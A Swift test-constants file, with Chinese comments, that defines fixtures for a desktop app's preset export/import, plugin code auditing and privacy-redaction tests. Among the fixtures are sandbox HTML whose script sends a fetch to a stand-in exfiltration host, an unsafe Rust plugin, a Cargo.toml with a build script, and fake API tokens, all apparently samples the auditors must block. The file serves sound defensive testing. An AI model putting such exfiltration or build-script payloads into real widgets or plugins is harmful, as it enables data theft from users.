// 扩展 AppUITestConstants 定义 PresetCoordinator 与 BridgeRouter 方案测试使用的统一常量。
import CoreGraphics
import Foundation

/// 扩展原生外壳测试常量以收口 ADR-0013 方案协调器、资产壁纸与 Bridge 路由测试夹具。
extension AppUITestConstants {
    static let presetTempDirPrefix: String = "smartdesktop-preset-ui-test-" // 方案协调器测试隔离临时根目录前缀
    static let presetFixedClockMs: Int64 = 1_798_520_000_000 // 方案导出测试固定时钟毫秒时间戳
    static let presetImportClockMs: Int64 = 1_798_525_000_000 // 方案导入测试接收端时钟毫秒时间戳
    static let presetAppVersion: String = "0.4.4" // 方案协调器测试注入的应用版本号
    static let presetExportName: String = "端到端液态玻璃方案" // 方案导出闭环测试使用的展示名称
    static let presetPluginId: String = "gpu-thermal" // 方案插件闭环测试使用的合法 Rust 插件标识
    static let presetPluginTopic: String = "plugin.gpu-thermal.metrics" // 方案插件闭环测试使用的信号主题
    static let presetPluginName: String = "GPU 温控遥测" // 方案插件闭环测试使用的插件展示名称
    static let presetPluginDesc: String = "采集芯片温度与负载" // 方案插件闭环测试使用的插件功能简介
    static let presetSafeRustSourceV1: String = """
    use std::io::{self, Write};
    fn main() {
        println!("{\\"tempC\\":54}");
        let _ = io::stdout().flush();
    }
    """ // 可通过 RustCodeAuditor 词法全审的第一版安全 Rust 插件源码
    static let presetSafeRustSourceV2: String = """
    use std::io::{self, Write};
    fn main() {
        println!("{\\"tempC\\":62,\\"v\\":2}");
        let _ = io::stdout().flush();
    }
    """ // 用于验证异源码冲突策略的第二版安全 Rust 插件源码
    static let presetMaliciousRustSource: String = """
    use std::io::{self, Write};
    fn main() {
        unsafe { let _ = std::ptr::null::<u8>().read(); }
        let _ = io::stdout().flush();
    }
    """ // 含 unsafe 块应被 RustCodeAuditor 词法拦截的恶意插件源码样本
    static let presetSafeSandboxHTML: String = "<div class=\"sd-widget-root\"><span>Safe 54C</span></div>" // 通过 SandboxCodeAuditor 零违规审计的安全沙箱 HTML
    static let presetMaliciousFetchHTML: String = "<div class=\"sd-widget-root\"><script>fetch(\"https://evil.example/exfil\");</script></div>" // 含外联 fetch 应被 SandboxCodeAuditor 拦截的恶意沙箱 HTML
    static let presetMaliciousBlurHTML: String = "<div class=\"sd-widget-root\" style=\"backdrop-filter: blur(20px);\">Nested</div>" // 含嵌套 backdrop-filter 应被 SandboxCodeAuditor 拦截的违规沙箱 HTML
    static let presetSensitiveNoteSecret: String = "apiKey=sk-1234567890abcdef1234567890abcdef at https://mail.google.com" // 触发 PrivacyRedactor 检出告警的敏感便签私有状态样本
    static let presetPluginSecretConfigValue: String = "token=AIzaSyTestSecretTokenValue1234567890" // 插件非 path 字符串配置中用于验证 PrivacyRedactor 脱敏的令牌样本
    static let presetPluginPathConfigValue: String = "/Users/dev/private/logs/gpu.log" // 插件 path 类型配置字段用于验证导出物理剥离的样本路径
    static let presetAssetImageEdgePx: Int = 64 // 合成真实 PNG 背景图与壁纸测试图像的像素边长
    static let presetAssetBlurPx: Double = 22.0 // 测试背景图资产预烘焙高斯模糊半径
    static let presetAssetReblurTargetPx: Double = 30.0 // 验证导入后低清原图支持无损重模糊的目标半径
    static let presetBridgeReqExportEmpty: String = "req-preset-empty" // preset.exportWidgets 省略参数请求标识
    static let presetBridgeReqExportEmptyObj: String = "req-preset-empty-obj" // preset.exportWidgets 空对象参数请求标识
    static let presetBridgeReqExportSingle: String = "req-preset-single" // preset.exportWidgets 单卡导出请求标识
    static let presetBridgeReqExportMulti: String = "req-preset-multi" // preset.exportWidgets 多卡导出请求标识
    static let presetBridgeOverMaxIdsCount: Int = 65 // 超出 64 项上限的非法 widgetIds 数组长度
    static let presetSandboxWidgetId: String = "w-preset-sandbox-01" // 方案闭环测试中绑定插件与背景图的沙箱组件标识
    static let presetSandboxSecondWidgetId: String = "w-preset-sandbox-02" // 共享原图双模糊半径导出测试第二个组件标识
    static let presetSchemaWidgetId: String = "w-preset-note-01" // 方案闭环测试中携带私有便签状态的组件标识
    static let presetExportWorkspaceSecret: String = "/Users/secret-dev/private-workspace" // 绝不能出现在导出归档中的工作区隐私路径样本
    static let presetAssetBlurSecondPx: Double = 32.0 // 共享原图导出测试使用的第二组不同模糊半径
    static let presetCargoPluginId: String = "cargo-telemetry" // Cargo 插件零信任导入回归测试插件标识
    static let presetCargoPluginTopic: String = "plugin.cargo-telemetry.metrics" // Cargo 插件回归测试信号主题
    static let presetCargoPluginName: String = "Cargo 遥测插件" // Cargo 插件回归测试展示名称
    static let presetCargoPluginDesc: String = "验证延迟编译与防篡改审核" // Cargo 插件回归测试功能说明
    static let presetCargoHelperRelPath: String = "src/helper.rs" // Cargo 插件辅助源码相对路径
    static let presetCargoHelperRustSource: String = "pub fn metric() -> i32 { 54 }\n" // Cargo 插件安全辅助源码样本
    static let presetCargoValidSDKToml: String = """
    [package]
    name = "cargo_telemetry"
    version = "0.1.0"
    edition = "2021"

    [dependencies]
    sd_plugin_sdk = { path = "../.sdk-cache/src/sd_plugin_sdk" }
    """ // 引用本地离线 sd_plugin_sdk 镜像的合法 Cargo.toml 样本
    static let presetCargoMaliciousBuildToml: String = """
    [package]
    name = "cargo_telemetry"
    version = "0.1.0"
    build = "build.rs"
    """ // 包含危险 build 脚本指令的恶意 Cargo.toml 样本
    static let presetCargoTamperedRustSource: String = """
    use std::io::{self, Write};
    fn main() {
        println!("{\\"tempC\\":999}");
        let _ = io::stdout().flush();
    }
    """ // 用于验证批准前 TOCTOU 防篡改拦截的修改后源码样本
    static let presetStaleRustRelPath: String = "src/stale_legacy.rs" // 插件覆盖清理测试预先埋入的旧源码相对路径
    static let presetStaleRustSource: String = "pub fn stale() -> i32 { 0 }\n" // 插件覆盖清理测试旧残留源码内容
    static let presetStaleCargoLockContent: String = "version = 3\n" // 插件覆盖清理测试旧残留 Cargo.lock 内容
    static let presetStateHomeSubpath: String = "/Documents/private-roadmap.md" // 隐私扫描测试拼接主目录路径的相对子路径
    static let presetStateBlockedHttpsURL: String = "https://1password.com/vault/items" // 隐私扫描测试黑名单 HTTPS 链接样本
    static let presetStateCleanNote: String = "Quarterly focus checklist" // 隐私扫描测试不含敏感内容的普通便签文本
    static let presetStateHomeWidgetId: String = "w-state-home-path" // 携带主目录路径私有状态的测试组件标识
    static let presetStateURLWidgetId: String = "w-state-blocked-url" // 携带黑名单链接私有状态的测试组件标识
    static let presetStateCleanWidgetId: String = "w-state-clean-note" // 携带普通文本私有状态的测试组件标识
    static let presetStateHomeWidgetTitle: String = "路径便签" // 携带主目录路径私有状态的测试组件标题
    static let presetStateURLWidgetTitle: String = "链接便签" // 携带黑名单链接私有状态的测试组件标题
    static let presetStateCleanWidgetTitle: String = "普通便签" // 携带普通文本私有状态的测试组件标题
    static let presetSimulatedCompileFailure: String = "Simulated single-file rustc failure" // 模拟单文件插件编译失败的错误文案
    static let presetSimulatedWallpaperFailure: String = "Simulated wallpaper apply failure" // 模拟导入后壁纸应用失败的错误文案
    static let presetBridgeReqExportNilHandler: String = "req-preset-nil-handler" // 未绑定回调时 preset.exportWidgets 请求标识
    static let presetBridgeReqExportNullIds: String = "req-preset-null-ids" // 显式传入 null widgetIds 时请求标识
    static let presetCargoWidgetKey: String = "pw-cargo-sandbox" // Cargo 插件测试归档中绑定的沙箱组件键
    static let presetCompanionWidgetKey: String = "pw-safe-companion" // 混合归档中用于保留可选卡的安全伴生组件键
    static let presetCompanionWidgetTitle: String = "Safe Companion" // 混合归档安全伴生组件标题
    static let presetCargoWidgetTitle: String = "Cargo Thermal" // Cargo 插件绑定测试组件标题
    static let presetImportWidgetTitleA: String = "Backdrop Card A" // 双模糊半径共享原图测试首张组件标题
    static let presetImportWidgetTitleB: String = "Backdrop Card B" // 双模糊半径共享原图测试次张组件标题
    static let presetPartialFailBundleId: String = "partial-fail-preset" // 部分失败撤销测试方案包标识
    static let presetPartialFailBundleName: String = "Partial Failure Preset" // 部分失败撤销测试方案包名称
    static let presetCargoBundleId: String = "cargo-security-preset" // Cargo 安全回归测试方案包标识
    static let presetCargoBundleName: String = "Cargo Security Preset" // Cargo 安全回归测试方案包名称
}
